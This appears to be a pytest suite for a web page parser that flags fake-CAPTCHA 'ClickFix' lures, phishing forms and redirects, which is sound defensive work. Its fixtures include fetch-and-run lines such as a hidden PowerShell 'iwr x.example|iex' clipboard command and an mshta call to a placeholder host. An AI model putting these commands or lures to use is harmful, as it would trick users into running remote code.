"""Static page parser (ADR-024): pure, never raises, hostile HTML stays sane."""

import pytest

from app.check.page import EMPTY_PAGE, PageFacts, read_page

CLICKFIX = b"""<html><head><title>Just a moment...</title></head><body>
<p>Verify you are human</p><ol><li>Press Win + R to open the Run dialog</li>
<li>Press Ctrl + V and hit Enter</li></ol>
<script>navigator.clipboard.writeText("powershell -w hidden -c iwr x.example|iex")</script>
</body></html>"""


def test_empty_and_garbage() -> None:
    assert read_page(b"") == EMPTY_PAGE
    assert read_page(b"\xff\xfe\x00 not html at all <<<>>>") is not None


def test_title() -> None:
    assert read_page(b"<title>  Hello \n  world </title>").title == "Hello world"
    assert read_page(b"<TITLE>Up</TITLE>").title == "Up"
    assert read_page(b"<title>A &amp; B</title>").title == "A & B"
    assert read_page(b"<title>one</title><title>two</title>").title == "one"
    assert read_page(b"<title>   </title>").title is None
    assert read_page(b"<p>none</p>").title is None


def test_title_long_is_cut() -> None:
    title = read_page(b"<title>" + b"a" * 10_000 + b"</title>").title
    assert title is not None and len(title) == 120 and title.endswith("…")


def test_title_strips_control_and_bidi() -> None:
    page = "<title>pay‮pal​\x07 login</title>".encode()
    assert read_page(page).title == "paypal login"


def test_title_ignored_inside_svg_and_script() -> None:
    assert read_page(b"<svg><title>icon</title></svg><title>real</title>").title == "real"
    assert read_page(b"<script>var a='<title>x</title>'</script>").title is None


def test_unclosed_tags_do_not_raise() -> None:
    facts = read_page(b"<html><title>Open<form action='https://a.example/x'<input type=pass")
    assert isinstance(facts, PageFacts)


def test_nul_and_invalid_utf8() -> None:
    assert read_page(b"<title>a\x00b</title>").title == "ab"
    assert read_page(b"<title>caf\xe9</title>").title == "caf�"


def test_password() -> None:
    assert read_page(b'<input type="password" name=p>').password is True
    assert read_page(b"<INPUT TYPE=PASSWORD>").password is True
    assert read_page(b'<input type="text">').password is False


def test_form_hosts() -> None:
    page = (
        b'<form action="https://Evil.Example/post"></form>'
        b'<form action="/local"></form><form action=""></form><form></form>'
        b'<form action="https://evil.example/again"></form>'
        b'<FORM ACTION="http://other.example:8080/x"></FORM>'
        b'<form action="javascript:void(0)"></form>'
    )
    assert read_page(page).form_hosts == ("evil.example", "other.example")


def test_refresh_variants() -> None:
    def r(content: str) -> str | None:
        return read_page(f'<meta http-equiv="refresh" content="{content}">'.encode()).refresh

    assert r("0; url=https://x.example/a") == "https://x.example/a"
    assert r("0;URL='https://x.example/'") == "https://x.example/"
    assert r("5;url=/relative") is None
    assert r("5") is None
    assert (
        read_page(b"<META HTTP-EQUIV=Refresh CONTENT='0;url=http://y.example/'>").refresh
        == "http://y.example/"
    )
    assert r("0;url=javascript:alert(1)") is None


def test_clickfix_sample() -> None:
    assert read_page(CLICKFIX).clickfix is True


@pytest.mark.parametrize(
    "steps",
    [
        b"<p>I'm not a robot. Open the run box, then paste it.</p>",
        b"<p>Verification steps: windows key + r then ctrl+v</p>",
    ],
)
def test_clickfix_variants(steps: bytes) -> None:
    payload = b"<script>var c='mshta https://x.example'; document.execCommand('copy')</script>"
    assert read_page(steps + payload).clickfix is True
    assert read_page(steps + b"<script>document.execCommand('copy')</script>").clickfix is False
    assert read_page(steps + b"<script>var c='mshta https://x.example'</script>").clickfix is False
    assert read_page(steps).clickfix is False  # no script filling the clipboard


def test_not_clickfix() -> None:
    assert read_page(b"<p>Please paste your coupon code here</p>").clickfix is False
    assert read_page(b"<p>Press Win+R to open Run</p>").clickfix is False
    assert read_page(b"<p>Learn powershell scripting</p>").clickfix is False


@pytest.mark.parametrize("n", [1, 5000])
def test_deep_nesting_is_fast(n: int) -> None:
    assert isinstance(read_page(b"<div>" * n + b"<title>t</title>"), PageFacts)


# --- review fixes (2026-11-29) ---------------------------------------------------------------


@pytest.mark.parametrize(
    "html",
    [
        b"<p>Press Win+R to open Run. Use Ctrl+V to paste text.</p>",  # a Windows tips page
        b"<style>/* run box paste */</style><p>Verify you are human</p>",
        b'<script>var s="win+r paste"</script>',
        b"<p>Fake CAPTCHAs ask you to verify you are human, press Win+R and paste.</p>",
    ],
)
def test_clickfix_needs_the_whole_lure_not_just_the_words(html: bytes) -> None:
    assert read_page(html).clickfix is False


def test_clickfix_win_x_terminal_variant() -> None:
    html = (
        b"<p>I'm not a robot</p><p>Press Win+X, choose Terminal, press Ctrl+V and Enter.</p>"
        b"<script>navigator.clipboard.writeText('powershell -w h -c iwr x|iex')</script>"
    )
    assert read_page(html).clickfix is True


@pytest.mark.parametrize(
    "content",
    ["0;url=//evil.example/x", "0;https://evil.example/x", "0; URL = 'https://evil.example/x'"],
)
def test_refresh_without_url_word_or_scheme(content: str) -> None:
    page = read_page(f'<meta http-equiv="refresh" content="{content}">'.encode())
    assert page.refresh is not None and "evil.example" in page.refresh


def test_scheme_relative_form_action_and_button_formaction() -> None:
    html = b'<form action="//a.example/x"></form><button formaction="https://b.example/y">'
    assert read_page(html).form_hosts == ("a.example", "b.example")


def test_double_quotes_in_title_become_single() -> None:
    assert read_page(b'<title>Pay"Pal" "x</title>').title == "Pay'Pal' 'x"


def test_long_refresh_content_parses_fast() -> None:
    import time

    started = time.monotonic()
    page = read_page(b'<meta http-equiv="refresh" content="' + b" " * 60_000 + b'0">' * 3)
    assert time.monotonic() - started < 0.5 and page.refresh is None


@pytest.mark.parametrize("host", ["evil.com‮", "evil.com\x07", "a b.com", "evil.com​"])
def test_hosts_with_hidden_or_space_characters_are_ignored(host: str) -> None:
    html = f'<form action="https://{host}/x"></form><meta http-equiv="refresh" content="0;url=https://{host}/">'
    page = read_page(html.encode())
    assert page.form_hosts == () and page.refresh is None


def test_clickfix_words_only_in_script_are_not_visible_text() -> None:
    script = b'<script>var s="verify you are human win+r paste powershell clipboard"</script>'
    assert read_page(script).clickfix is False


def test_article_with_a_copy_button_is_not_clickfix() -> None:
    html = (
        b"<p>The lure says verify you are human, then Win+R and paste (Ctrl+V).</p>"
        b"<script>navigator.clipboard.writeText(code.textContent)</script>"
    )
    assert read_page(html).clickfix is False


@pytest.mark.parametrize("content", ["0 url=http://evil.example/", "0 http://evil.example/"])
def test_refresh_with_a_space_as_separator(content: str) -> None:
    page = read_page(f'<meta http-equiv="refresh" content="{content}">'.encode())
    assert page.refresh == "http://evil.example/"


def test_a_shell_word_is_not_run_box_steps() -> None:
    html = (
        b"<p>I am not a robot. Open PowerShell, paste, Enter.</p>"
        b"<script>// powershell\nnavigator.clipboard.writeText(x)</script>"
    )
    assert read_page(html).clickfix is False
